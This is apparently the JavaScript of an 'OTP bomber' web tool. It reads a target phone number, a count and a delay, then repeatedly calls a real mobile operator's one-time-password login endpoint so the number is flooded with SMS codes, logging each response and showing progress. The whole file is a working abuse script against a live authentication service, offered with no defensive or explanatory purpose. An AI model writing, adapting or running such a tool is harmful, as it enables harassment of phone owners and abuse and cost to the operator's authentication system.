document.getElementById("sendBtn").addEventListener("click", () => {
    const phone = document.getElementById("phone").value.trim();
    const count = parseInt(document.getElementById("count").value);
    const delay = parseInt(document.getElementById("delay").value);
    const logBox = document.getElementById("logBox");
    const progressContainer = document.getElementById("progressContainer");
    const progressBar = document.getElementById("progressBar");

    if (!phone) {
        alert("Please enter a phone number");
        return;
    }
    if (count < 1) {
        alert("Number of OTPs must be at least 1");
        return;
    }

    logBox.innerHTML = "";
    progressBar.style.width = "0%";
    progressContainer.style.display = "block";

    let completed = 0;

    for (let i = 1; i <= count; i++) {
        setTimeout(() => {
            fetchOTP(phone, i, logBox, () => {
                completed++;
                const progressPercent = Math.round((completed / count) * 100);
                progressBar.style.width = progressPercent + "%";
                if (completed === count) {
                    setTimeout(() => {
                        progressContainer.style.display = "none";
                    }, 500);
                }
            });
        }, i * delay);
    }
});

function fetchOTP(phone, index, logBox, callback) {
    const url = `https://apis.mytel.com.mm/myid/authen/v1.0/login/method/otp/get-otp?phoneNumber=${phone}`;

    fetch(url, { method: "GET" })
        .then(response => {
            addLog(`Request ${index}: Response ${response.status}`, logBox);
            callback();
        })
        .catch(error => {
            addLog(`Request ${index}: Error ${error}`, logBox);
            callback();
        });
}

function addLog(message, logBox) {
    const div = document.createElement("div");
    div.className = "log-item";
    div.textContent = message;
    logBox.appendChild(div);
    logBox.scrollTop = logBox.scrollHeight;
}